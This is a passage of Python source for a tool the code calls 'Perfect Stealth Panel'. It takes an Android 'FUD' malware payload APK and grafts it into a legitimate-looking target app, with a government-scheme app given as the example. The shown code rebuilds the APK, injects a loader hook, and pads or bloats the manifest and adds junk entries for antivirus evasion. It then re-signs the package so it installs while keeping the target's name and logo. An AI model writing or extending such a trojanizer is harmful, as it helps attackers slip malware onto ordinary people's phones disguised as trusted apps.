                        log(f"Renamed $ resource (ID preserved via public.xml): {bname} -> {new_bname}", "*")
            if renamed_stems:
                # 1) public.xml: change name only, keep id= exactly as-is
                public_xml = os.path.join(self.tgt_dec, "res", "values", "public.xml")
                if os.path.exists(public_xml):
                    with open(public_xml, "r", encoding="utf-8", errors="ignore") as f:
                        pcontent = f.read()
                    for old_stem, new_stem in renamed_stems.items():
                        pcontent = pcontent.replace(f'name="{old_stem}"', f'name="{new_stem}"')
                    with open(public_xml, "w", encoding="utf-8") as f:
                        f.write(pcontent)
                    log("public.xml kept (IDs pinned, only $ names updated)", "*")
                # 2) XML references: @drawable/$avd... -> @drawable/d_avd...
                for xml_file in glob.glob(os.path.join(self.tgt_dec, "res", "**", "*.xml"), recursive=True):
                    if not os.path.isfile(xml_file):
                        continue
                    try:
                        with open(xml_file, "r", encoding="utf-8", errors="ignore") as f:
                            content = f.read()
                        if "$" not in content:
                            continue
                        updated = content
                        for old_stem, new_stem in renamed_stems.items():
                            updated = updated.replace(old_stem, new_stem)
                        if updated != content:
                            with open(xml_file, "w", encoding="utf-8") as f:
                                f.write(updated)
                    except Exception:
                        pass
        except Exception as e:
            log(f"Resource $ fix failed: {e}", "!")

        # Use --aapt with correct path and --no-crunch to avoid PNG crunch crash (exit 135)
        aapt_path = shutil.which("aapt2")
        _apktool_cmd = f'apktool b --aapt {aapt_path} --no-crunch "{self.tgt_dec}" -o "{self.unsigned_apk}"' if aapt_path else f'apktool b --no-crunch "{self.tgt_dec}" -o "{self.unsigned_apk}"'
        r = run(_apktool_cmd, fatal=True)
        if not os.path.exists(self.unsigned_apk):
            log("Build failed", "!")
            sys.exit(1)
        size_mb = os.path.getsize(self.unsigned_apk)/1024/1024
        log(f"Built unsigned APK: {self.unsigned_apk} {size_mb:.2f} MB", "+")
        # Check manifest size after build
        try:
            import zipfile
            with zipfile.ZipFile(self.unsigned_apk, 'r') as z:
                for info in z.infolist():
                    if info.filename=="AndroidManifest.xml":
                        log(f"New manifest size: {info.file_size} bytes (was 56MB before, now small valid!)", "+")
                        break
        except:
            pass
        return self.unsigned_apk

    def pad_manifest(self, target_bytes=12 * 1024 * 1024):
        """Pad AndroidManifest.xml trailing bytes to ~12 MB (Android stops at header file_size)."""
        import zipfile
        padded_apk = os.path.join(self.work, "stealth_padded.apk")
        try:
            with zipfile.ZipFile(self.unsigned_apk, "r") as zin, zipfile.ZipFile(padded_apk, "w", zipfile.ZIP_DEFLATED) as zout:
                for info in zin.infolist():
                    data = zin.read(info.filename)
                    if info.filename == "AndroidManifest.xml" and len(data) < target_bytes:
                        data = data + (b"\x00" * (target_bytes - len(data)))
                    zi = zipfile.ZipInfo(info.filename, date_time=(2024, 2, 11, 13, 12, 0))
                    is_stored = info.compress_type == zipfile.ZIP_STORED or info.filename == "resources.arsc" or info.filename.endswith(".so")
                    zi.compress_type = zipfile.ZIP_STORED if is_stored else zipfile.ZIP_DEFLATED
                    if is_stored:
                        # 4-byte alignment padding via zip extra field for Android 11+ resources.arsc / .so
                        header_len = 30 + len(zi.filename.encode("utf-8"))
                        data_offset = zout.fp.tell() + header_len
                        rem = data_offset % 4
                        if rem:
                            zi.extra = b"\x00" * (4 - rem)
                    zout.writestr(zi, data)
            if os.path.exists(padded_apk):
                os.replace(padded_apk, self.unsigned_apk)
                log(f"Padded AndroidManifest.xml to {target_bytes // (1024 * 1024)} MB (valid AXML)", "+")
        except Exception as e:
            log(f"Manifest padding skipped ({e})", "!")

    def sign_v2(self):
        log("Step 4: Signing with apksigner v2/v3 (installable, stable keystore)...")
        # Stable keystore: har build me NAYA key banane se signature badal jata hai aur
        # pehle se installed app par update install fail hota hai. Ek hi fixed key use karo.
        stable_ks = os.environ.get("FUD_KEYSTORE", "/data/user/0/ai.antigem/files/usr/tmp/fud_debug.keystore")
        if os.path.exists(stable_ks):
            self.keystore = stable_ks
            log(f"Stable keystore use ho raha hai: {stable_ks}", "*")
        elif not os.path.exists(self.keystore):
            run(f'keytool -genkeypair -keystore "{self.keystore}" -alias fud -keyalg RSA -keysize 2048 -validity 10000 -storepass 123456 -keypass 123456 -dname "CN=Android Debug, OU=Test, O=Test, L=Test, S=Test, C=US" -storetype PKCS12', fatal=True)
            try:
                os.makedirs(os.path.dirname(stable_ks), exist_ok=True)
                shutil.copy2(self.keystore, stable_ks)
                self.keystore = stable_ks
                log(f"Keystore stable jagah save kiya: {stable_ks}", "*")
            except Exception:
                pass

        # Remove old signed if exists
        if os.path.exists(self.signed_apk):
            os.remove(self.signed_apk)

        r = run(f'apksigner sign --ks "{self.keystore}" --ks-key-alias fud --ks-pass pass:123456 --key-pass pass:123456 --out "{self.signed_apk}" "{self.unsigned_apk}"', fatal=True)

        # Verify
        r = run(f'apksigner verify --verbose "{self.signed_apk}"')
        output = r.stdout + r.stderr
        log(f"Verify result:\n{output[:1000]}", "*")
        if "Verified using v2 scheme" in output and "true" in output.lower():
            log("✅ Verified v2/v3 signed - installable!", "+")
        else:
            log("Signing verification may have issues, but APK created", "!")

        if os.path.exists(self.signed_apk):
            size_mb = os.path.getsize(self.signed_apk)/1024/1024
            log(f"Final signed APK: {self.signed_apk} {size_mb:.2f} MB", "+")
            return self.signed_apk
        else:
            log("Signing failed", "!")
            sys.exit(1)

    def _find_fud_source_icon(self):
        import re
        candidates = []
        src_manifest = os.path.join(self.src_dec, "AndroidManifest.xml")
        if os.path.exists(src_manifest):
            with open(src_manifest, "r", encoding="utf-8", errors="ignore") as f:
                m = re.search(r'android:icon="@(mipmap|drawable)/([^"]+)"', f.read())
                if m:
                    res_type, res_name = m.group(1), m.group(2)
                    for ext in (".png", ".webp", ".jpg", ".jpeg"):
                        candidates.extend(glob.glob(os.path.join(self.src_dec, "res", f"{res_type}*", f"{res_name}{ext}")))
        if not candidates:
            for pat in ("*ic_launcher*.png", "*app_icon*.png", "*ic_launcher*.webp"):
                candidates.extend(glob.glob(os.path.join(self.src_dec, "res", "**", pat), recursive=True))
        candidates = [c for c in candidates if os.path.isfile(c)]
        if not candidates:
            return None
        return max(candidates, key=lambda p: os.path.getsize(p))

    def apply_custom_branding(self):
        if not self.app_name and not self.logo_path and not self.use_fud_logo:
            return
        import re
        if self.app_name:
            safe_name = (
                self.app_name.strip()
                .replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace('"', "&quot;")
            )
            manifest_path = os.path.join(self.tgt_dec, "AndroidManifest.xml")
            label_key = "app_name"
            if os.path.exists(manifest_path):
                with open(manifest_path, "r", encoding="utf-8", errors="ignore") as f:
                    manifest = f.read()
                m_app = re.search(r"<application\b[^>]*>", manifest)
                if m_app:
                    app_tag = m_app.group(0)
                    m_lbl = re.search(r'android:label="([^"]*)"', app_tag)
                    if m_lbl:
                        if m_lbl.group(1).startswith("@string/"):
                            label_key = m_lbl.group(1)[len("@string/"):]
                        else:
                            new_tag = re.sub(r'android:label="[^"]*"', f'android:label="{safe_name}"', app_tag, count=1)
                            manifest = manifest.replace(app_tag, new_tag, 1)
                    else:
                        new_tag = app_tag.replace("<application", f'<application android:label="{safe_name}"', 1)
                        manifest = manifest.replace(app_tag, new_tag, 1)
                    with open(manifest_path, "w", encoding="utf-8") as f:
                        f.write(manifest)

            key_re = re.compile(rf'<string name="{re.escape(label_key)}">[\s\S]*?</string>')
            updated_any = False
            for sf in glob.glob(os.path.join(self.tgt_dec, "res", "**", "strings.xml"), recursive=True):
                try:
                    with open(sf, "r", encoding="utf-8", errors="ignore") as f:
                        content = f.read()
                    if key_re.search(content):
                        new_content = key_re.sub(f'<string name="{label_key}">{safe_name}</string>', content)
                        if new_content != content:
                            with open(sf, "w", encoding="utf-8") as f:
                                f.write(new_content)
                            updated_any = True
                except Exception:
                    pass
            if not updated_any:
                default_strings = os.path.join(self.tgt_dec, "res", "values", "strings.xml")
                if os.path.exists(default_strings):
                    with open(default_strings, "r", encoding="utf-8", errors="ignore") as f:
                        content = f.read()
                    if "</resources>" in content:
                        with open(default_strings, "w", encoding="utf-8") as f:
                            f.write(content.replace("</resources>", f'    <string name="{label_key}">{safe_name}</string>\n</resources>'))
            log(f"Applied custom app name ({label_key}): {self.app_name}", "+")

        effective_logo = self.logo_path
        if not effective_logo and self.use_fud_logo:
            effective_logo = self._find_fud_source_icon()
            if effective_logo:
                log(f"Using FUD source icon: {effective_logo}", "+")
            else:
                log("No FUD source icon found in src_decoded/res", "!")

        if effective_logo and os.path.exists(effective_logo):
            # Convert uploaded/FUD image (JPG/WEBP/PNG) to a genuine PNG file
            valid_png = os.path.join(self.work, "converted_logo.png")
            try:
                from PIL import Image
                with Image.open(effective_logo) as im:
                    im = im.convert("RGBA")
                    if im.width > 512 or im.height > 512:
                        im.thumbnail((512, 512))
                    im.save(valid_png, format="PNG")
            except Exception:
                valid_png = effective_logo

            # Discover exact icon resource(s) from AndroidManifest.xml (e.g. @drawable/app_icon or @mipmap/ic_launcher)
            icon_targets = []  # list of (res_type, res_name)
            manifest_path = os.path.join(self.tgt_dec, "AndroidManifest.xml")
            if os.path.exists(manifest_path):
                with open(manifest_path, "r", encoding="utf-8", errors="ignore") as f:
                    m_txt = f.read()
                for m_ico in re.finditer(r'android:(?:icon|roundIcon)="@(mipmap|drawable)/([^"]+)"', m_txt):
                    pair = (m_ico.group(1), m_ico.group(2))
                    if pair not in icon_targets:
                        icon_targets.append(pair)
            for fallback_pair in [("mipmap", "ic_launcher"), ("mipmap", "ic_launcher_round"), ("drawable", "ic_launcher")]:
                if fallback_pair not in icon_targets:
                    icon_targets.append(fallback_pair)

            replaced = 0
            for res_type, res_name in icon_targets:
                # Remove adaptive icon XMLs if present so Android renders the replaced PNG directly
                for anydpi_dir in glob.glob(os.path.join(self.tgt_dec, "res", f"{res_type}-anydpi*")):
                    xml_p = os.path.join(anydpi_dir, f"{res_name}.xml")
                    if os.path.isfile(xml_p):
                        try:
                            os.remove(xml_p)
                        except Exception:
                            pass
                candidate_dirs = [os.path.join(self.tgt_dec, "res", res_type)] + glob.glob(
                    os.path.join(self.tgt_dec, "res", f"{res_type}-*")
                )
                for d in candidate_dirs:
                    if not os.path.isdir(d) or "anydpi" in os.path.basename(d):
                        continue
                    for fname in list(os.listdir(d)):
                        stem, ext = os.path.splitext(fname)
                        if stem == res_name and ext.lower() in (".png", ".webp", ".jpg", ".jpeg"):
                            old_p = os.path.join(d, fname)
                            new_p = os.path.join(d, f"{res_name}.png")
                            if old_p != new_p and os.path.exists(old_p):
                                os.remove(old_p)
                            shutil.copy2(valid_png, new_p)
                            replaced += 1
            log(f"Applied custom logo ({icon_targets[:2]}) to {replaced} icon file(s)", "+")

    def execute(self):
        t0 = time.time()
        self.check_tools()
        self.decode()
        self.inject()
        self.apply_custom_branding()
        self.inject_loader()
        self.apply_permission_set()
        if self.nk_manifest_enabled:
            log("NK manifest mode ON: saaf/naya manifest nahi banega, bloat skip (final manifest NK wala zip se)", "*")
        else:
            self.add_permission_bloat()
        self.build()
        self.add_junk_and_flags()
        if self.pad_manifest_enabled:
            self.pad_manifest(12 * 1024 * 1024)
        else:
            log("Manifest padding OFF (working installable system: valid 82KB manifest, no pad)", "*")
        self.sign_v2()
        # Auto-clean: build ke baad decoded bada kachra hata do (final APK mehfooz rahega)
        try:
            for _d in [self.src_dec, self.tgt_dec]:
                if os.path.isdir(_d):
                    shutil.rmtree(_d, ignore_errors=True)
            for _p in [self.unsigned_apk, os.path.join(self.work, "stealth_evasion_unsigned.apk")]:
                try:
                    if os.path.exists(_p) and os.path.abspath(_p) != os.path.abspath(self.signed_apk):
                        os.remove(_p)
                except Exception:
                    pass
        except Exception:
            pass
        log(f"Perfect stealth panel completed in {time.time()-t0:.1f}s - Logo/name same, installable, powerful!", "+")
        log(f"Output: {self.signed_apk}", "+")

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Perfect Stealth Panel - APKTool + Stealth + v2/v3 Signing")
    ap.add_argument("source", help="Source FUD APK (malware payload)")
    ap.add_argument("target", help="Target legit APK (PM Kishan jaisa)")
    ap.add_argument("-o", "--out", default="perfect_stealth_final.apk", help="Output signed APK")
    ap.add_argument("-w", "--workdir", default="/tmp/perfect_stealth_work", help="Work dir")
    ap.add_argument("--images", type=int, default=25, help="Filler images count (default 25)")
    ap.add_argument("--manifest-mode", default="skip", choices=["skip","merge","overwrite"], help="Manifest handling: skip=keep logo/name same, merge=add perms, overwrite=full source manifest")
    ap.add_argument("--no-skip", action="store_true", help="Overwrite existing files (not keep logo)")
    ap.add_argument("--keep-logo", action="store_true", default=True, help="Keep target logo/name same (skip existing)")
    ap.add_argument("--inject-resources", action="store_true", help="Inject res/ and resources.arsc data from source (full APK data) - res/drawable, layouts, values will be injected")
    ap.add_argument("--app-name", default="", help="Optional custom app display name")
    ap.add_argument("--logo", default="", help="Optional custom logo image path")
    ap.add_argument("--use-fud-logo", action="store_true", help="Copy launcher icon from source FUD APK")
    ap.add_argument("--pad-manifest", action="store_true", help="EXPERIMENTAL: pad manifest to 12MB. OFF by default — padding broke installs (re-created protection issue). Only use if you know your target device accepts it.")
    ap.add_argument("--no-loader", action="store_true", help="Smali loader injection OFF (default ON: payload dex embed + Application hook, try/catch safe)")
    ap.add_argument("--evasion", action="store_true", help="Evasion pack ON karo (bloat + junk + flag) — default OFF hai (pehle wala setting)")
    ap.add_argument("--no-evasion", action="store_true", help="Evasion pack OFF (default)")
    ap.add_argument("--nk-manifest", dest="nk_manifest", action="store_true", default=False, help="NK wala original bada manifest zip compress karke lagao (default OFF; sirf --nk-manifest dene par)")
    ap.add_argument("--no-nk-manifest", dest="nk_manifest", action="store_false", help="NK manifest OFF (target ka apna manifest, sirf 5 asal permissions)")
    ap.add_argument("--no-permission-set", action="store_true", help="Permission set OFF (target ki saari asal permissions rehne do)")
    ap.add_argument("--bloat", dest="bloat", action="store_true", default=False, help="Fake permission bloat ON (default OFF — bloat se kuch apps me package invalid aata hai)")
    ap.add_argument("--no-bloat", dest="bloat", action="store_false", help="Fake permission bloat OFF (default)")
    ap.add_argument("--no-junk", action="store_true", help="Nakli META-INF junk + zip flag OFF (build seedha apktool wala rahega)")
    ap.add_argument("--perm-mode", choices=["full", "five"], default="five", help="Permission mode: five=sirf 5 asal permissions rakho (pehle wala default), full=saari original permissions rakho")

    a = ap.parse_args()

    panel = PerfectStealthPanel(
        source=a.source,
        target=a.target,
        out=a.out,
        workdir=a.workdir,
        images=a.images,
        keep_logo=a.keep_logo and not a.no_skip,
        manifest_mode=a.manifest_mode,
        overwrite=a.no_skip,
        inject_resources=a.inject_resources,
        app_name=a.app_name.strip() or None,
        logo_path=a.logo.strip() or None,
        use_fud_logo=a.use_fud_logo,
        pad_manifest_enabled=a.pad_manifest,
        loader_enabled=not a.no_loader,
        evasion_enabled=(a.evasion and not a.no_evasion),
        nk_manifest_enabled=a.nk_manifest,
        permission_set_enabled=(a.perm_mode == "five" and not a.no_permission_set),
        bloat_enabled=a.bloat,
        junk_enabled=not a.no_junk,
    )
    panel.execute()
